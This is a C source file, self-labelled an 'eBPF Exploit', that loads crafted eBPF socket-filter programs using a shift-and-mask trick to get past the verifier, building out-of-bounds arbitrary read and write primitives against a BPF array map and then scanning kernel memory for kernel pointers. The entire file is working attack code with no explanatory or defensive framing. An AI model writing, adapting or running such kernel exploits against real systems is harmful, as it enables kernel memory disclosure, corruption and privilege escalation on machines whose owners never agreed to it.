#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){c,d,s,o,i})
#define LDV(D,F,O) I(BPF_LD|0x18|BPF_IMM,D,BPF_PSEUDO_MAP_VALUE,0,F),I(0,0,0,0,O)
#define MI(D,V) I(BPF_ALU64|BPF_MOV|BPF_K,D,0,0,V)
#define MR(D,S) I(BPF_ALU64|BPF_MOV|BPF_X,D,S,0,0)
#define AI(O,D,V) I(BPF_ALU64|O|BPF_K,D,0,0,V)
#define AR(O,D,S) I(BPF_ALU64|O|BPF_X,D,S,0,0)
#define JI(O,D,V,F) I(BPF_JMP|O|BPF_K,D,0,F,V)
#define LX(D,S,O) I(BPF_LDX|0x18|BPF_MEM,D,S,O,0)
#define SX(D,S,O) I(BPF_STX|0x18|BPF_MEM,D,S,O,0)
#define EX() I(BPF_JMP|BPF_EXIT,0,0,0,0)

char log_buf[0x100000];

int bpf_(int c,union bpf_attr*a,int s){return syscall(__NR_bpf,c,a,s);}

int map_c(int t,int k,int v,int m){
    union bpf_attr a={.map_type=t,.key_size=k,.value_size=v,.max_entries=m};
    return bpf_(BPF_MAP_CREATE,&a,sizeof(a));
}

int map_u(int f,void*k,void*v){
    union bpf_attr a={.map_fd=f,.key=(uint64_t)k,.value=(uint64_t)v};
    return bpf_(BPF_MAP_UPDATE_ELEM,&a,sizeof(a));
}

int map_l(int f,void*k,void*v){
    union bpf_attr a={.map_fd=f,.key=(uint64_t)k,.value=(uint64_t)v};
    return bpf_(BPF_MAP_LOOKUP_ELEM,&a,sizeof(a));
}

int prog_l(struct bpf_insn*p,int n,int log){
    union bpf_attr a={
        .prog_type=BPF_PROG_TYPE_SOCKET_FILTER,.insns=(uint64_t)p,.insn_cnt=n,
        .license=(uint64_t)"GPL",.log_level=log?2:0,.log_size=log?sizeof(log_buf):0,
        .log_buf=log?(uint64_t)log_buf:0
    };
    int r=bpf_(BPF_PROG_LOAD,&a,sizeof(a));
    if(r<0&&log){printf("ERR:%s\n%s\n",strerror(errno),log_buf);}
    return r;
}

int prog_r(int f){
    char d[64]={0};
    union bpf_attr a={.test.prog_fd=f,.test.data_in=(uint64_t)d,.test.data_size_in=64,.test.repeat=1};
    return bpf_(BPF_PROG_TEST_RUN,&a,sizeof(a));
}

int mfd;

int oob_arb_read(int64_t off){
    struct bpf_insn p[]={
        LDV(6,mfd,0),
        LX(7,6,0),
        AI(BPF_AND,7,0x3F),
        MI(8,1),
        AR(BPF_LSH,8,7),
        MI(9,63),
        AR(BPF_ARSH,8,9),
        MI(1,off&0xFFFFFFFF),
        MI(2,(off>>32)&0xFFFFFFFF),
        AI(BPF_LSH,2,32),
        AR(BPF_OR,1,2),
        AR(BPF_AND,8,1),
        AR(BPF_ADD,6,8),
        LX(0,6,0),
        LDV(1,mfd,0),
        SX(1,0,8),
        SX(1,8,16),
        MI(0,0),
        EX(),
    };
    return prog_l(p,sizeof(p)/sizeof(p[0]),1);
}

int oob_arb_write(int64_t off,uint64_t val){
    struct bpf_insn p[]={
        LDV(6,mfd,0),
        LX(7,6,0),
        AI(BPF_AND,7,0x3F),
        MI(8,1),
        AR(BPF_LSH,8,7),
        MI(9,63),
        AR(BPF_ARSH,8,9),
        MI(1,off&0xFFFFFFFF),
        MI(2,(off>>32)&0xFFFFFFFF),
        AI(BPF_LSH,2,32),
        AR(BPF_OR,1,2),
        AR(BPF_AND,8,1),
        AR(BPF_ADD,6,8),
        /* Load value to write */
        MI(3,val&0xFFFFFFFF),
        MI(4,(val>>32)&0xFFFFFFFF),
        AI(BPF_LSH,4,32),
        AR(BPF_OR,3,4),
        SX(6,3,0),
        MI(0,0),
        EX(),
    };
    return prog_l(p,sizeof(p)/sizeof(p[0]),1);
}

uint64_t arb_read(int64_t off){
    uint32_t k=0;uint64_t v[32]={0};
    v[0]=63;
    map_u(mfd,&k,v);
    int fd=oob_arb_read(off);
    if(fd<0)return 0;
    prog_r(fd);
    map_l(mfd,&k,v);
    close(fd);
    return v[1];
}

void arb_write(int64_t off,uint64_t val){
    uint32_t k=0;uint64_t v[32]={0};
    v[0]=63;
    map_u(mfd,&k,v);
    int fd=oob_arb_write(off,val);
    if(fd<0)return;
    prog_r(fd);
    close(fd);
}

int main(){
    printf("=== eBPF Exploit ===\n");
    mfd=map_c(BPF_MAP_TYPE_ARRAY,4,0x100,1);
    if(mfd<0){perror("map");exit(1);}
    printf("map fd: %d\n",mfd);

    printf("Testing OOB read at offset 0...\n");
    uint64_t v=arb_read(0);
    printf("Read: 0x%lx\n",v);

    printf("Testing OOB read at offset 0x100...\n");
    v=arb_read(0x100);
    printf("Read: 0x%lx\n",v);

    printf("Testing OOB read at offset 0x1000...\n");
    v=arb_read(0x1000);
    printf("Read: 0x%lx\n",v);

    /* Try to find kernel pointers */
    printf("\nScanning for kernel pointers...\n");
    for(int64_t o=0;o<0x10000;o+=8){
        v=arb_read(o);
        if((v&0xFFFF000000000000ULL)==0xFFFF000000000000ULL){
            printf("Found kernel ptr at +0x%lx: 0x%lx\n",o,v);
            break;
        }
    }

    close(mfd);
    return 0;
}
